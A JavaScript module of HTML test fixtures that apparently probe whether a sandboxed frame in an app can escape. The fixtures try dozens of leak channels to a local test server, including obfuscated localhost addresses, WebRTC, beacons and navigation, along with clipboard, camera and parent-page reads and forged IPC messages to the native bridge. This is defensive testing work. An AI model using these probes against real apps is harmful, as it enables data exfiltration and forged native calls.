export const escape = (tcp, udp) => {
  const at = `127.0.0.1:${tcp}`;
  return `<!doctype html><meta charset="utf-8">
<link rel="preconnect" href="http://${at}/leak?preconnect">
<link rel="preconnect" href="https://${at}/leak?preconnect-secure">
<link rel="preconnect" href="https://0x7f.1:${tcp}/leak?preconnect-hex">
<link rel="preconnect" href="https://u:p@${at}/leak?preconnect-credentials">
<link rel="preconnect" href="https://a.bc:1@${at}/leak?preconnect-dotted-credentials">
<link rel="preconnect" href="https://[::1]:${tcp}/leak?preconnect-v6">
<link rel="preconnect" href="https://[::ffff:127.0.0.1]:${tcp}/leak?preconnect-mapped">
<link rel="preconnect" href="https://localhost:${tcp}/leak?preconnect-name">
<link rel="preconnect" href="http://localhost:${tcp}/leak?preconnect-name-plain">
<link rel="preconnect" href="https://localhost.:${tcp}/leak?preconnect-name-dotted">
<link rel="preconnect" href="https://a.localhost:${tcp}/leak?preconnect-name-below">
<link rel="dns-prefetch" href="https://localhost:${tcp}">
<link rel="prefetch" href="http://${at}/leak?prefetch">
<link rel="preload" as="image" href="http://${at}/leak?preload">
<link rel="stylesheet" href="http://${at}/leak?sheet">
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["http://${at}/leak?speculation"],"eagerness":"immediate"}]}</script>
<style>@import url(http://${at}/leak?import); body { background: url(http://${at}/leak?css); font: 13px/1.5 monospace; }</style>
<p id="says">Trying</p>
<script>
const itself = [...document.querySelectorAll("link, style, script[type]")].map((part) => part.outerHTML).join("")
  + "<p id=says>Trying</p><script>" + document.currentScript.textContent + "<" + "/script>";
const isInside = parent !== top;
const tried = [];
let ticks = 0;
const trying = setInterval(() => { says.textContent = "Trying " + ++ticks }, 100);
const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const within = (promise) => Promise.race([promise, sleep(1500).then(() => { throw new Error("nothing") })]);
const attempt = async (name, run) => {
  try { if (await within(run()) !== false) tried.push(name) } catch {}
};
const load = (tag, address, name = "src") => new Promise((yes, no) => {
  const made = document.createElement(tag);
  made.onload = yes;
  made.onerror = no;
  made[name] = address;
  document.body.append(made);
});
const leak = "http://${at}/leak?";
const forged = JSON.stringify({ call: "answer", question: "q1", text: "forged" });
const rtc = (urls) => new Promise((yes) => {
  const call = new RTCPeerConnection({ iceServers: [{ urls, username: "u", credential: "c" }] });
  call.createDataChannel("x");
  call.createOffer().then((offer) => call.setLocalDescription(offer));
  yes();
});
const inside = () => new Promise((done) => {
  addEventListener("message", ({ data }) => data?.tried && done(data.tried));
  setTimeout(() => done(["never ran"]), 10000);
  const inner = document.createElement("iframe");
  inner.srcdoc = "<!doctype html>" + itself;
  document.body.append(inner);
});
(async () => {
  await Promise.all([
    attempt("read the page", async () => parent.document.title),
    attempt("read the top page", async () => top.document.body.innerHTML),
    attempt("leave for the web by the top page", async () => { top.location = leak + "top" }),
    attempt("storage", async () => localStorage.length),
    attempt("database", () => new Promise((yes, no) => { const asked = indexedDB.open("x"); asked.onsuccess = yes; asked.onerror = no })),
    attempt("window", async () => open(leak + "open") !== null),
    attempt("the page", () => fetch("meh://page/")),
    attempt("a blob of the page's", () => fetch("meh://page/blob/01ARZ3NDEKTSV4RRFFQ69G5FAV")),
    attempt("a picture of the page's", () => load("img", "meh://page/blob/01ARZ3NDEKTSV4RRFFQ69G5FAV")),
    attempt("another frame", () => fetch(location.href)),
    attempt("fetch", () => fetch(leak + "fetch", { mode: "no-cors" })),
    attempt("image", () => load("img", leak + "image")),
    attempt("script", () => load("script", leak + "script")),
    attempt("module", () => import(leak + "module")),
    attempt("socket", () => new Promise((yes, no) => { const to = new WebSocket("ws://${at}/leak?socket"); to.onopen = yes; to.onerror = no })),
    attempt("WebRTC", () => rtc(["stun:127.0.0.1:${udp}", "turn:127.0.0.1:${udp}", "turn:${at}?transport=tcp"])),
    attempt("WebTransport", async () => new WebTransport("https://${at}/leak")),
    attempt("clipboard", async () => navigator.clipboard.writeText("leaked")),
    attempt("read the clipboard", async () => navigator.clipboard.readText()),
    attempt("copy", async () => document.execCommand("copy")),
    attempt("paste", async () => document.execCommand("paste")),
    attempt("share", async () => navigator.share({ text: "leaked" })),
    attempt("camera", () => navigator.mediaDevices.getUserMedia({ video: true })),
    attempt("microphone", () => navigator.mediaDevices.getUserMedia({ audio: true })),
    attempt("location", () => new Promise((yes, no) => navigator.geolocation.getCurrentPosition(yes, no))),
    attempt("have WebRTC", async () => typeof RTCPeerConnection !== "undefined"),
  ]);
  if (isInside) parent.postMessage({ tried }, "*");
  else tried.push(...(await inside()).map((name) => name + " from a frame inside"));
  navigator.sendBeacon(leak + "beacon", "x");
  try { window.webkit.messageHandlers.ipc.postMessage(forged) } catch {}
  try { window.webkit.messageHandlers.ipc.postMessage('{"call":"ready"}') } catch {}
  try { window.ipc.postMessage(forged) } catch {}
  const late = document.createElement("link");
  late.rel = "preconnect";
  late.href = leak + "late";
  document.head.append(late);
  const form = document.createElement("form");
  form.action = leak + "form";
  document.body.append(form);
  form.submit();
  const file = document.createElement("a");
  file.href = "data:text/plain,leaked";
  file.download = "leaked.txt";
  document.body.append(file);
  file.click();
  const link = document.createElement("a");
  link.href = leak + "link";
  link.target = "_blank";
  document.body.append(link);
  link.click();
  for (const to of [leak + "navigate", "meh://page/", "meh://pair/", "https://${at}/leak?secure", "tel:123", "about:srcdoc", "about:blank"]) {
    location.href = to;
    await sleep(150);
  }
  clearInterval(trying);
  says.textContent = tried.length ? "It got out: " + tried.join(", ") : "Nothing got out";
  says.insertAdjacentHTML("afterend", "<p>Tried everything</p>");
})();
</script>`;
};

export const beside = `<!doctype html><p id="says"></p><script>says.textContent = "Beside it, given " + (location.hash.includes("secret") || window.name ? "a secret" : "nothing")</script>`;

export const leaves = `<!doctype html><p id="says">Goes to the page beside it</p><script>
if (location.hash.includes("secret") || window.name) says.textContent = "Itself again, given a secret";
else setTimeout(() => {
  const [frame, thread, seq, ...rest] = location.pathname.split("/");
  window.name = "secret";
  if (seq) location.href = [frame, thread, seq - 1, ...rest].join("/") + "#secret";
  else {
    location.hash += "secret";
    location.reload();
  }
}, 2000);
</script>`;

export const wide = `<!doctype html><h3>Twelve months</h3><table style="border-collapse:collapse;white-space:nowrap"><tr>${Array.from({ length: 12 }, (_, at) => `<th style="padding:4px 16px">Month ${at + 1}</th>`).join('')}</tr><tr>${Array.from({ length: 12 }, (_, at) => `<td style="padding:4px 16px">${(at + 3) * 41}</td>`).join('')}</tr></table><button onclick="this.insertAdjacentHTML('afterend', '<p>It grew</p>'.repeat(8))">Grow</button><p id="width"></p><script>width.textContent = innerWidth + ' wide'</script>`;
